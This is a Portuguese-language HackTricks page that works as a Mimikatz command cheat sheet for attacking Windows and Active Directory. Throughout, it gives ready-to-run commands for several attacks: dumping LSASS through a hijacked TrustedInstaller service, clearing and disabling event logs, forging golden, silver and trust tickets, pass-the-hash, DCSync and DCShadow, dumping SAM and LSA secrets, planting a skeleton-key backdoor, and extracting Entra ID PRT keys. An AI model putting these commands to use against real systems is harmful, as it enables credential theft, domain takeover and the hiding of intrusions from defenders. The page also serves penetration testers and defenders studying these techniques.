# Mimikatz

{{#include ../../banners/hacktricks-training.md}}


**Esta página é baseada em uma página do [adsecurity.org](https://adsecurity.org/?page_id=1821)**. Consulte o original para mais informações!<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="lm-and-clear-text-in-memory"></span>LM e texto simples na memória

A partir do Windows 8.1 e do Windows Server 2012 R2, foram implementadas medidas significativas para proteger contra o roubo de credenciais:

- **Hashes LM e senhas em texto simples** não são mais armazenados na memória, para aumentar a segurança. Uma configuração específica do Registro, _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ , deve ser configurada com o valor DWORD `0` para desabilitar a Autenticação Digest, garantindo que senhas em "texto simples" não sejam armazenadas em cache no LSASS.

- A **Proteção LSA** foi introduzida para proteger o processo da Autoridade de Segurança Local (LSA) contra leitura não autorizada de memória e injeção de código. Isso é feito marcando o LSASS como um processo protegido. A ativação da Proteção LSA envolve:
  1. Modificar o Registro em _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa_ , definindo `RunAsPPL` como `dword:00000001`.
  2. Implementar um Objeto de Política de Grupo (GPO) que imponha essa alteração no Registro em todos os dispositivos gerenciados.

Apesar dessas proteções, ferramentas como o Mimikatz podem contornar a Proteção LSA usando drivers específicos, embora essas ações provavelmente sejam registradas nos logs de eventos.

Em estações de trabalho modernas, isso é ainda mais importante porque **o Credential Guard é habilitado por padrão em muitos sistemas Windows 11 22H2+ e Windows Server 2025 associados a um domínio e que não são controladores de domínio**, enquanto **o LSASS como PPL é habilitado por padrão em novas instalações do Windows 11 22H2+**. Na prática, isso significa que `sekurlsa::logonpasswords` geralmente fornece menos dados do que as técnicas mais antigas faziam esperar, e os operadores recorrem cada vez mais a **minidespejos offline**, à **extração de chaves Kerberos (`sekurlsa::ekeys`)** ou a **módulos voltados para CloudAP/PRT**. Para saber mais sobre a proteção, consulte [Proteções de credenciais do Windows](credentials-protections.md).

### <span class="translation-source-anchor" id="counteracting-sedebugprivilege-removal"></span>Contornar a remoção de SeDebugPrivilege

Os administradores normalmente têm SeDebugPrivilege, que lhes permite depurar programas. Esse privilégio pode ser restringido para impedir despejos de memória não autorizados, uma técnica comum usada por invasores para extrair credenciais da memória. No entanto, mesmo com esse privilégio removido, a conta TrustedInstaller ainda pode realizar despejos de memória usando uma configuração de serviço personalizada:

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

Isso permite despejar a memória de `lsass.exe` em um arquivo, que pode então ser analisado em outro sistema para extrair credenciais:

```
# privilege::debug
# sekurlsa::minidump lsass.dmp
# sekurlsa::logonpasswords
```

## <span class="translation-source-anchor" id="mimikatz-options"></span>Opções do Mimikatz

A adulteração de logs de eventos no Mimikatz envolve duas ações principais: limpar os logs de eventos e corrigir o serviço de Eventos para impedir o registro de novos eventos. Abaixo estão os comandos para realizar essas ações:

#### <span class="translation-source-anchor" id="clearing-event-logs"></span>Limpar logs de eventos

O Mimikatz oferece o comando `event::clear`. Ele chama a API do Windows para limpar o log de eventos clássico selecionado. O padrão é `Security`; `/log:` seleciona outro log, e o chamador precisa ter permissões para limpá-lo. Isso não é o mesmo que `event::drop`, que tenta impedir a gravação de novos registros.<sup>[[4]](#references)</sup>

```bash
mimikatz "event::clear /log:Security" exit
```

#### <span class="translation-source-anchor" id="experimental-feature-patching-the-event-service"></span>Recurso experimental: correção do serviço de eventos

- **Comando**: `event::drop`
- Este comando experimental foi projetado para modificar o comportamento do Serviço de Registro de Eventos, impedindo-o efetivamente de registrar novos eventos.
- Exemplo: `mimikatz "privilege::debug" "event::drop" exit`

- O comando `privilege::debug` garante que o Mimikatz opere com os privilégios necessários para modificar serviços do sistema.
- Em seguida, o comando `event::drop` aplica uma correção ao serviço de Registro de Eventos.

### <span class="translation-source-anchor" id="kerberos-ticket-attacks"></span>Ataques com tíquetes Kerberos

Use os comandos abaixo como lembretes rápidos de sintaxe. As páginas dedicadas aos [tíquetes dourados](../active-directory-methodology/golden-ticket.md), [tíquetes prateados](../active-directory-methodology/silver-ticket.md), [tíquetes de diamante](../active-directory-methodology/diamond-ticket.md) e [over-pass-the-hash / pass-the-key](../active-directory-methodology/over-pass-the-hash-pass-the-key.md) contêm as informações atualizadas sobre AES/PAC/opsec.

### <span class="translation-source-anchor" id="golden-ticket-creation"></span>Criação de tíquete dourado

Um tíquete dourado permite a representação de identidade com acesso a todo o domínio. Comando e parâmetros principais:

- Comando: `kerberos::golden`
- Parameters:
  - `/domain`: O nome do domínio.
  - `/sid`: O identificador de segurança (SID) do domínio.
  - `/user`: O nome de usuário a ser representado.
  - `/krbtgt`: O hash NTLM da conta de serviço KDC do domínio.
  - `/ptt`: Injeta o tíquete diretamente na memória.
  - `/ticket`: Salva o tíquete para uso posterior.

Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="silver-ticket-creation"></span>Criação de tíquete prateado

Tíquetes prateados concedem acesso a serviços específicos. Comando e parâmetros principais:

- Comando: Semelhante ao tíquete dourado, mas direcionado a serviços específicos.
- Parameters:
  - `/service`: O serviço a ser visado (por exemplo, cifs, http).
  - Outros parâmetros semelhantes aos do tíquete dourado.

Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="trust-ticket-creation"></span>Criação de tíquete de confiança

Os Trust Tickets são usados para acessar recursos entre domínios, aproveitando relações de confiança. Comando e parâmetros principais:

- Comando: semelhante ao Golden Ticket, mas para relações de confiança.
- Parameters:
  - `/target`: O FQDN do domínio de destino.
  - `/rc4`: O hash NTLM da conta de confiança.

Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

### <span class="translation-source-anchor" id="additional-kerberos-commands"></span>Comandos Kerberos adicionais

- **Listar tíquetes**:

  - Comando: `kerberos::list`
  - Lista todos os tíquetes Kerberos da sessão do usuário atual.

- **Passar o cache**: `kerberos::ptc` lê um arquivo `.ccache` do MIT/Heimdal, **não** um arquivo `.kirbi`. Informe o caminho do arquivo como argumento posicional: `mimikatz "kerberos::ptc C:\Temp\user.ccache" exit`.<sup>[[5]](#references)</sup>

- **Passar o tíquete**: `kerberos::ptt` lê um arquivo `.kirbi` ou um diretório com esses arquivos. Também aceita um caminho posicional, não `/ticket:`: `mimikatz "kerberos::ptt C:\Temp\ticket.kirbi" exit`. Consulte [Passar o tíquete](../active-directory-methodology/pass-the-ticket.md) para ver o fluxo de trabalho mais amplo.<sup>[[6]](#references)</sup>

- **Limpar tíquetes**:
  - Comando: `kerberos::purge`
  - Remove todos os tíquetes Kerberos da sessão.
  - Útil antes de usar comandos de manipulação de tíquetes para evitar conflitos.

### <span class="translation-source-anchor" id="over-pass-the-hash--pass-the-key"></span>Sobrepassagem do hash / passagem da chave

Se `RC4` estiver desabilitado ou não for confiável, o Mimikatz pode inserir **chaves Kerberos AES128/AES256** na sessão de logon atual, em vez de usar apenas um hash NT. Isso costuma ser mais adequado a domínios modernos do que tratar `sekurlsa::pth` como exclusivo de NTLM.<sup>[[1]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::ekeys" exit
mimikatz "sekurlsa::pth /user:svc_sql /domain:corp.local /aes256:<AES256_HEX> /run:powershell.exe" exit
mimikatz "sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /impersonate" exit
```

`/impersonate` reutiliza o processo atual em vez de iniciar um novo console, o que é útil quando você quer executar imediatamente comandos como `lsadump::dcsync` no mesmo contexto.

### <span class="translation-source-anchor" id="active-directory-tampering"></span>Adulteração do Active Directory

- **DCShadow**: Faz temporariamente uma máquina atuar como um DC para manipular objetos do AD. Consulte [DCShadow](../active-directory-methodology/dcshadow.md).

  - `mimikatz "lsadump::dcshadow /object:targetObject /attribute:attributeName /value:newValue" exit`

- **DCSync**: Imita um DC para solicitar dados de senha. Consulte [DCSync](../active-directory-methodology/dcsync.md).
  - `mimikatz "lsadump::dcsync /user:targetUser /domain:targetDomain" exit`

### <span class="translation-source-anchor" id="credential-access"></span>Acesso a credenciais

- **LSADUMP::LSA**: Extrair credenciais da LSA.

  - `mimikatz "lsadump::lsa /inject" exit`

- **LSADUMP::NetSync**: Personificar um DC usando os dados de senha de uma conta de computador.

  - _Nenhum comando específico para NetSync foi fornecido no contexto original._

- **LSADUMP::SAM**: Acessar o banco de dados SAM local.

  - `mimikatz "lsadump::sam" exit`

- **LSADUMP::Secrets**: Descriptografar segredos armazenados no registro.

  - `mimikatz "lsadump::secrets" exit`

- **LSADUMP::SetNTLM**: Definir um novo hash NTLM para um usuário.

  - `mimikatz "lsadump::setntlm /user:targetUser /ntlm:newNtlmHash" exit`

- **LSADUMP::Trust**: Recuperar informações de autenticação de confiança.
  - `mimikatz "lsadump::trust" exit`

### <span class="translation-source-anchor" id="cloud-credentials--entra-id"></span>Credenciais de nuvem / Entra ID

Em hosts **Entra ID** ou **associados a um domínio híbrido** , `sekurlsa::cloudap` pode expor material em cache do **Primary Refresh Token (PRT)** no LSASS. Seu `ProofOfPossesionKey.KeyValue` é o blob da chave de sessão protegido por DPAPI, não a chave já descriptografada.<sup>[[7]](#references)[[8]](#references)</sup> Para usar `/unprotect`, execute `dpapi::cloudapkd` como `SYSTEM` (por exemplo, `token::elevate` em uma sessão elevada do Mimikatz), ou primeiro preencha o cache de chaves do Mimikatz com `sekurlsa::dpapi`. `privilege::debug`, por si só, não altera o contexto do chamador do DPAPI.<sup>[[8]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::cloudap" "token::elevate" "dpapi::cloudapkd /keyvalue:<KEYVALUE> /unprotect" exit
mimikatz "dpapi::cloudapkd /context:<CONTEXT> /derivedkey:<DERIVED_KEY> /prt:<PRT>" exit
```

Copie o **correspondente** `Context` e `Derived Key` do primeiro comando para o segundo; o Mimikatz gera um novo contexto quando nenhum é fornecido. Mesmo para uma chave protegida por TPM, o Mimikatz pode derivar uma chave de assinatura usando o TPM no dispositivo original. Não é necessário exportar a chave em texto claro, mas um resultado bem-sucedido de chave derivada pode assinar um cookie do navegador.<sup>[[7]](#references)</sup>

Uma string PRT, por si só, não é suficiente, pois o Microsoft Entra exige prova de posse da chave de sessão associada.<sup>[[9]](#references)</sup> Consulte [recuperação de chave DPAPI](../windows-local-privilege-escalation/dpapi-extracting-passwords.md) para outras opções de chave mestra e [Pass the PRT](https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/pass-the-prt.html) para a cadeia do lado da nuvem.

### <span class="translation-source-anchor" id="miscellaneous"></span>Diversos

- **MISC::Skeleton**: Injetar uma backdoor no LSASS de um DC.
  - `mimikatz "privilege::debug" "misc::skeleton" exit`

### <span class="translation-source-anchor" id="privilege-escalation"></span>Escalonamento de privilégios

- **PRIVILEGE::Backup**: Obter privilégios de backup.

  - `mimikatz "privilege::backup" exit`

- **PRIVILEGE::Debug**: Obter privilégios de depuração.
  - `mimikatz "privilege::debug" exit`

### <span class="translation-source-anchor" id="credential-dumping"></span>Extração de credenciais

- **SEKURLSA::LogonPasswords**: Mostrar credenciais de usuários conectados.

  - `mimikatz "sekurlsa::logonpasswords" exit`

- **SEKURLSA::Tickets**: Extrair tickets Kerberos da memória.
  - `mimikatz "sekurlsa::tickets /export" exit`

### <span class="translation-source-anchor" id="sid-and-token-manipulation"></span>Manipulação de SID e Token

- **SID::add/modify**: Alterar SID e SIDHistory.

  - Adicionar: `mimikatz "sid::add /user:targetUser /sid:newSid" exit`
  - Modificar: _Não há um comando específico para modificar no contexto original._

- **TOKEN::Elevate**: Personificar tokens.
  - `mimikatz "token::elevate /domainadmin" exit`

### <span class="translation-source-anchor" id="terminal-services"></span>Serviços de Terminal

- **TS::MultiRDP**: Permitir várias sessões RDP.

  - `mimikatz "ts::multirdp" exit`

- **TS::Sessions**: Listar sessões TS/RDP.
  - _Nenhum comando específico foi fornecido para TS::Sessions no contexto original._

### <span class="translation-source-anchor" id="vault"></span>Cofre

- Extrair senhas do Cofre do Windows.
  - `mimikatz "vault::cred /patch" exit`




## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [As ferramentas do hacker – módulos do Mimikatz](https://tools.thehacker.recipes/mimikatz/modules/)
- [2] [Synacktiv – WHFB e Entra ID: conheça seu novo fluxo de cache](https://www.synacktiv.com/en/publications/whfb-and-entra-id-say-hello-to-your-new-cache-flow)
- [3] [Referência de comandos do Mimikatz](https://adsecurity.org/?page_id=1821)
- [4] [Código-fonte do módulo de eventos do Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_event.c)
- [5] [Código-fonte do módulo ccache do Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos_ccache.c)
- [6] [Código-fonte do módulo Kerberos do Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos.c)
- [7] [Implementação do CloudAP DPAPI do Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/dpapi/packages/kuhl_m_dpapi_cloudap.c)
- [8] [Investigando mais a fundo o Primary Refresh Token](https://dirkjanm.io/digging-further-into-the-primary-refresh-token/)
- [9] [Proteção do Primary Refresh Token do Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/devices/concept-primary-refresh-token)
{{#include ../../banners/hacktricks-training.md}}
